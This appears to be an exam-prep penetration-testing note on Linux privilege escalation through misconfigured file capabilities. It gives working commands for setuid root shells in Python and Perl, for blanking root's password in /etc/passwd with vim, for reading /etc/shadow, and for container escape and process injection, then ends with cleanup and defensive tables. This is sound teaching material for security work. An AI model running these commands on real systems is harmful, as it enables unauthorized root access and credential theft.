# Linux Capabilities — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** A binary has dangerous Linux capabilities set (e.g., `cap_setuid`, `cap_dac_override`, `cap_sys_admin`).
>
> **FLOW:** ENUMERATE → IDENTIFY CAPABILITY → MATCH BINARY → EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `getcap -r /` → `capsh --decode` → GTFOBins capability check
>
> **GOAL:** Execute code / commands with elevated privileges, commonly `root`, bypassing traditional SUID restrictions.

---

## 🎯 OBJECTIVE

Exploit misconfigured capabilities on Linux binaries to execute code with elevated privileges. Capabilities provide fine-grained privilege control, but when assigned to interpreters, editors, or utilities, they can be abused to gain root access without requiring SUID bits.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# System-wide capability enumeration
getcap -r / 2>/dev/null

# Filter for dangerous capabilities
getcap -r / 2>/dev/null | grep -E "(setuid|setgid|sys_admin|dac_override|chown|fowner|ptrace|sys_module)"

# Common binary directories
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \; 2>/dev/null
```

## Manual

### Capability Enumeration

```bash
# Check specific binaries
getcap $(which vim python python3 perl ruby) 2>/dev/null

# Check a specific file
getcap /usr/bin/vim.basic
```

### Decode Capability Hex (Container Context)

```bash
# Read current process capabilities
cat /proc/1/status | grep Cap

# Decode hex to human-readable format
capsh --decode=$(cat /proc/1/status | grep CapEff | awk '{print $2}')
```

> [!CHECK]  
> **High-risk capabilities:**
> 
> - `cap_setuid` — Change effective UID to any user (including root)
>     
> - `cap_setgid` — Change effective GID to any group
>     
> - `cap_sys_admin` — Broad administrative privileges (mount, namespaces)
>     
> - `cap_dac_override` — Bypass file read/write/execute permissions
>     
> - `cap_chown` — Change file ownership to any UID/GID
>     
> - `cap_fowner` — Bypass file ownership checks
>     
> - `cap_sys_ptrace` — Trace/debug any process (container escape)
>     
> - `cap_sys_module` — Load/unload kernel modules
> 
> **Question:** Does the binary with this capability have functionality I can abuse?

### Container Detection

```bash
# Check if running inside a container
cat /proc/1/cgroup | grep docker

# Check container capabilities
cat /proc/self/status | grep Cap
```

> [!CHECK]  
> Look for:
> 
> - `cap_sys_admin` — Potential container escape via mount/namespaces
>     
> - `cap_sys_ptrace` — Potential container escape via process injection
>     
> - `cap_sys_module` — Kernel module loading (host compromise)

---

# 🧭 02 — DECISION TREE

```text
                     CAPABILITY FOUND
                          │
                          ▼
                 What capability is set?
                          │
        ┌─────────────────┼─────────────────┐
        │                 │                 │
        ▼                 ▼                 ▼
   cap_setuid       cap_dac_override   cap_sys_admin
   cap_setgid       cap_chown          cap_sys_ptrace
                    cap_fowner         cap_sys_module
        │                 │                 │
        ▼                 ▼                 ▼
   Interpreter      Editor / File     System-level
   available?       operation         operation
        │                 │                 │
       YES               YES               YES
        │                 │                 │
        ▼                 ▼                 ▼
   setuid(0) +      Edit /etc/passwd   Mount / Namespace
   exec shell       or read shadow     manipulation
        │                 │                 │
        ▼                 ▼                 ▼
      ROOT            ROOT /            ROOT /
                      Shadow hash       Container Escape
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — cap_setuid (UID Manipulation)

> [!WHEN]  
> An interpreter (Python, Perl, Ruby) has `cap_setuid` capability set.

### CHECK

```bash
getcap $(which python python3 perl ruby) 2>/dev/null
```

### EXPLOIT — Python

```bash
python3 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash", "-p")'
```

### EXPLOIT — Perl

```bash
perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/bash";'
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

### NEXT

```text
Root shell?
 ├── YES → Collect proof → Cleanup
 └── NO  → Check capability flags (+eip vs +ep)
```

---

## Attack Vector 2 — cap_dac_override (File Permission Bypass)

> [!WHEN]  
> An editor (vim, nano) has `cap_dac_override` capability set, allowing bypass of file permission checks.

### CHECK

```bash
getcap /usr/bin/vim.basic
```

### EXPLOIT — Interactive

```bash
/usr/bin/vim.basic /etc/passwd

# Remove 'x' from root line:
# Before: root:x:0:0:root:/root:/bin/bash
# After:  root::0:0:root:/root:/bin/bash

# Save and exit
:wq
```

### EXPLOIT — Non-interactive

```bash
# Remove root password via vim with cap_dac_override
echo -e ':%s/^root:[^:]*:/root::/\nwq!' | /usr/bin/vim.basic -es /etc/passwd

# Verify change
head -n1 /etc/passwd
```

### ESCALATE

```bash
# Switch to root (no password required)
su root
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

### NEXT

```text
Root shell?
 ├── YES → Collect proof → Cleanup
 └── NO  → Verify /etc/passwd modification
```

---

## Attack Vector 3 — cap_sys_admin (Administrative Access)

> [!WHEN]  
> A binary has `cap_sys_admin` capability, providing broad administrative privileges including mount operations and namespace manipulation.

### CHECK

```bash
getcap $(which mount python3) 2>/dev/null
```

### EXPLOIT — Mount Filesystem

```bash
# Bind mount sensitive directories
mount -o bind /etc/shadow /tmp/shadow_copy
cat /tmp/shadow_copy

# Mount proc filesystem
mkdir /tmp/proc_mount
mount -t proc proc /tmp/proc_mount
```

### EXPLOIT — Container Escape

```bash
# If inside container with cap_sys_admin
mkdir /tmp/host_fs
mount /dev/sda1 /tmp/host_fs
chroot /tmp/host_fs /bin/bash
```

### VERIFY

```bash
id
ls -la /tmp/host_fs
```

> [!SUCCESS]  
> Expected: Access to host filesystem or sensitive files

### NEXT

```text
Host filesystem accessible?
 ├── YES → Extract credentials / Modify files → Cleanup
 └── NO  → Check namespace restrictions
```

---

## Attack Vector 4 — cap_sys_ptrace (Process Tracing)

> [!WHEN]  
> A binary has `cap_sys_ptrace` capability, allowing attachment to and debugging of other processes (potential container escape).

### CHECK

```bash
getcap $(which python3 gdb strace) 2>/dev/null
```

### EXPLOIT — Container Escape

```bash
# Attach to host process (PID 1) from container
python3 -c '
import ctypes
libc = ctypes.CDLL("libc.so.6")
# PTRACE_ATTACH to PID 1 (host init process)
libc.ptrace(16, 1, 0, 0)
'
```

### EXPLOIT — Process Injection

```bash
# If gdb has cap_sys_ptrace
gdb -p <TARGET_PID>
(gdb) call system("/bin/bash")
```

### VERIFY

```bash
id
ps aux | grep <TARGET_PID>
```

> [!SUCCESS]  
> Expected: Ability to read/write memory of target process or escape container

### NEXT

```text
Process attached?
 ├── YES → Extract credentials / Execute commands → Cleanup
 └── NO  → Check YAMA ptrace restrictions
```

---

## Attack Vector 5 — cap_chown / cap_fowner (Ownership Bypass)

> [!WHEN]  
> A binary has `cap_chown` or `cap_fowner` capability, allowing modification of file ownership or bypassing ownership checks.

### CHECK

```bash
getcap $(which python3 chown) 2>/dev/null
```

### EXPLOIT — cap_chown

```bash
# Change ownership of /etc/shadow to current user
python3 -c '
import os
os.chown("/etc/shadow", os.getuid(), os.getgid())
'

# Now read/write /etc/shadow normally
cat /etc/shadow
```

### EXPLOIT — cap_fowner

```bash
# Read shadow file directly despite root ownership
python3 -c '
with open("/etc/shadow", "r") as f:
    print(f.read())
'
```

### VERIFY

```bash
ls -la /etc/shadow
id
```

> [!SUCCESS]  
> Expected: Access to /etc/shadow or ability to modify file ownership

### NEXT

```text
Shadow file readable?
 ├── YES → Crack hashes / Modify password → Cleanup
 └── NO  → Check file capabilities
```

---

## Attack Vector 6 — cap_sys_module (Kernel Module Loading)

> [!WHEN]  
> A binary has `cap_sys_module` capability, allowing loading of kernel modules (complete host compromise).

### CHECK

```bash
getcap $(which insmod modprobe python3) 2>/dev/null
```

### EXPLOIT

```bash
# Load malicious kernel module
insmod /path/to/malicious.ko

# Or via Python
python3 -c '
import ctypes
libkmod = ctypes.CDLL("libkmod.so.1")
# Load kernel module
'
```

### VERIFY

```bash
lsmod | grep malicious
dmesg | tail
```

> [!SUCCESS]  
> Expected: Kernel module loaded with root privileges

### NEXT

```text
Module loaded?
 ├── YES → Execute kernel-level code → Cleanup
 └── NO  → Check kernel module signing
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
cat /etc/shadow
```

> [!SUCCESS]  
> Confirm that the security context actually changed to root.

For capability verification:

```bash
# Check current process capabilities
cat /proc/self/status | grep Cap

# Decode capabilities
capsh --print
```

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified files, capabilities, and configurations where the engagement requires cleanup.

### Restore /etc/passwd

```bash
# Restore root password hash
# Before: root::0:0:root:/root:/bin/bash
# After:  root:x:0:0:root:/root:/bin/bash
sed -i 's/^root::/root:x:/' /etc/passwd
```

### Restore Capabilities

```bash
# Remove dangerous capabilities
setcap -r /usr/bin/vim.basic
setcap -r $(which python3)

# Re-apply only necessary capabilities
setcap cap_net_raw+ep /usr/bin/ping
```

### Verify

```bash
getcap /usr/bin/vim.basic
head -n1 /etc/passwd
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX CAPABILITIES
│
├── cap_setuid on interpreter?
│      └── YES → setuid(0) + exec shell
│
├── cap_dac_override on editor?
│      └── YES → Edit /etc/passwd → Remove root password
│
├── cap_sys_admin on binary?
│      └── YES → Mount filesystems / Container escape
│
├── cap_sys_ptrace on binary?
│      └── YES → Attach to processes / Container escape
│
├── cap_chown / cap_fowner on binary?
│      └── YES → Read /etc/shadow / Modify file ownership
│
└── cap_sys_module on binary?
       └── YES → Load kernel modules → Full compromise
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Enumerate capabilities|`getcap -r / 2>/dev/null`|
|Filter dangerous caps|`getcap -r / \| grep -E "(setuid\|sys_admin\|dac_override)"`|
|Check specific binary|`getcap /usr/bin/vim.basic`|
|Decode capabilities|`capsh --decode=$(cat /proc/self/status \| grep CapEff \| awk '{print $2}')`|
|Python setuid exploit|`python3 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash", "-p")'`|
|Perl setuid exploit|`perl -e 'use POSIX; POSIX::setuid(0); exec "/bin/bash";'`|
|Remove capability|`setcap -r /usr/bin/vim.basic`|
|Set capability|`setcap cap_net_raw+ep /usr/bin/ping`|
|Current user|`id`|
|Current capabilities|`cat /proc/self/status \| grep Cap`|
|Container detection|`cat /proc/1/cgroup \| grep docker`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|cap_setuid abuse|Process execution with setuid calls|Remove unnecessary capabilities|
|cap_dac_override abuse|Unauthorized /etc/passwd modifications|Restrict editor capabilities|
|cap_sys_admin abuse|Unexpected mount operations|Limit to specific containers|
|cap_sys_ptrace abuse|Process attachment events|Enable YAMA ptrace restrictions|
|cap_chown/fowner abuse|File ownership changes|Audit capability assignments|
|cap_sys_module abuse|Kernel module loading|Enable module signing|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "a binary exists."**
> 
> The vulnerability is **a dangerous capability assigned to a binary that can be abused to escalate privileges or bypass security controls.**

> [!TLDR]  
> **1. Enumerate capabilities → 2. Identify dangerous caps → 3. Match binary functionality → 4. Exploit capability → 5. Verify escalation → 6. Clean up.**

> [!WARNING]  
> **Always check GTFOBins for the specific binary:**
> 
> https://gtfobins.github.io/
> 
> Many binaries with capabilities have documented exploitation methods.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

